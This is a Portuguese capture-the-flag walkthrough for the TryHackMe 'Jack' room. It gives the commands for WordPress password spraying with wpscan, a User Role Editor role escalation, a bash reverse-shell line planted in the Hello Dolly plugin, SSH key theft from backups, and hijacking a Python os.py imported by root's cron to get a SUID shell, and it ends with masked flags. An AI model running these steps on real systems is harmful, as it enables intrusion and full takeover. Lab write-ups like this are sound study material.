# Jack

Sala: [Jack](https://tryhackme.com/room/jack) · Challenge · Hard

O caminho passa por uma conta WordPress com poucos privilégios, o plugin User Role Editor, uma chave SSH esquecida em backup e um módulo Python gravável executado por uma tarefa de root. Inicie somente a Lab Machine. Use a Kali local conectada à VPN; a AttackBox não é necessária.

## 1. Descobrir uma conta WordPress

Adicione `jack.thm` ao arquivo `hosts` da Kali com o IP atual da máquina. Confirme as portas e enumere os usuários e plugins do WordPress:

```bash
export ALVO=<IP_DA_LAB_MACHINE>
printf '%s jack.thm\n' "$ALVO" | sudo tee -a /etc/hosts
nmap -Pn -sV -p22,80 "$ALVO"
wpscan --url http://jack.thm --enumerate u,ap
```

Os usuários encontrados incluem `jack`, `wendy` e `danny`. Teste a lista pequena `fasttrack.txt` pelo XML-RPC do site, com poucos processos. A senha de `wendy` aparece nessa lista; não é necessário percorrer a Rockyou inteira:

```bash
printf 'jack\nwendy\ndanny\n' > jack_users.txt
wpscan --url http://jack.thm --usernames jack_users.txt \
  --passwords /usr/share/wordlists/fasttrack.txt \
  --password-attack xmlrpc --max-threads 3
```

Entre em `/wp-admin/` como `wendy`. Verifique a versão do plugin **User Role Editor** no próprio site ou no arquivo `wp-content/plugins/user-role-editor/readme.txt`. Na versão vulnerável, a edição do próprio perfil aceita o parâmetro `ure_other_roles`. Intercepte o POST de atualização do perfil e acrescente `ure_other_roles=administrator` ao corpo codificado como formulário. Depois de salvar, confirme que o menu administrativo e o editor de plugins ficaram disponíveis.

## 2. Obter a flag de usuário

No editor de plugins, abra `Hello Dolly` (`hello.php`) e acrescente ao PHP um comando de retorno à Kali. Em outro terminal local, escute a porta escolhida antes de abrir o arquivo do plugin no navegador:

```bash
nc -lvnp 4444
```

```php
exec("bash -c 'bash -i >& /dev/tcp/<IP_DA_KALI_NA_VPN>/4444 0>&1'");
```

Acione `http://jack.thm/wp-content/plugins/hello.php` e confirme que a conexão chega ao listener como `www-data`. O tema do WordPress pode rejeitar edições de PHP por causa da verificação de erro fatal; o editor de plugin é o caminho que permite gravar o arquivo nesta sala. Remova o comando do plugin após estabelecer o acesso.

O lembrete em `/home/jack/reminder.txt` aponta para os backups. Leia a chave privada em `/var/backups/id_rsa`, copie a saída completa (inclusive as linhas de cabeçalho) para `jack.key` na Kali e use-a para acessar a conta Linux `jack`:

```bash
cat /var/backups/id_rsa
cat > jack.key  # cole a chave e pressione Ctrl+D
chmod 600 jack.key
ssh -i jack.key jack@"$ALVO"
cat /home/jack/user.txt
```

A saída de `user.txt` é a resposta da primeira pergunta.

## 3. Identificar a tarefa de root e elevar privilégios

Na sessão de `jack`, confira seus grupos, os logs de cron acessíveis ao grupo `adm` e os arquivos graváveis pelo grupo `family`:

```bash
id
grep -F '/opt/statuscheck/checker.py' /var/log/syslog
cat /opt/statuscheck/checker.py
find /usr/lib/python2.7 -group family -writable -type f 2>/dev/null | head
```

O script periódico executa Python como root e importa `os`. O módulo `/usr/lib/python2.7/os.py` é gravável pelo grupo `family`. Faça uma cópia antes de editá-lo. Acrescente uma única chamada à função `system` ao final do arquivo: quando o cron importar o módulo, ela criará uma cópia SUID de `bash` em `/tmp`.

```bash
cp /usr/lib/python2.7/os.py /tmp/os.py.jack.bak
printf '\nsystem("cp /bin/bash /tmp/jack-rootbash && chmod 4755 /tmp/jack-rootbash")\n' >> /usr/lib/python2.7/os.py
```

Aguarde a próxima execução do cron e confirme o proprietário e o bit SUID. Execute a cópia com `-p` para preservar o UID efetivo e leia a segunda flag:

```bash
ls -l /tmp/jack-rootbash
/tmp/jack-rootbash -p
id
cat /root/root.txt
```

Restaure `os.py` a partir da cópia e remova a cópia SUID quando terminar. Apague `jack.key` da Kali, retire a entrada temporária de `jack.thm` do arquivo `hosts` e encerre a Lab Machine.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | Gain initial access and obtain the user flag. | `005...` |
| 1 | 2 | Escalate your privileges to root. Whats the root flag? | `b8b...` |

## Arquivos auxiliares

Todos os comandos necessários estão nesta página; a sala não requer scripts adicionais do repositório.
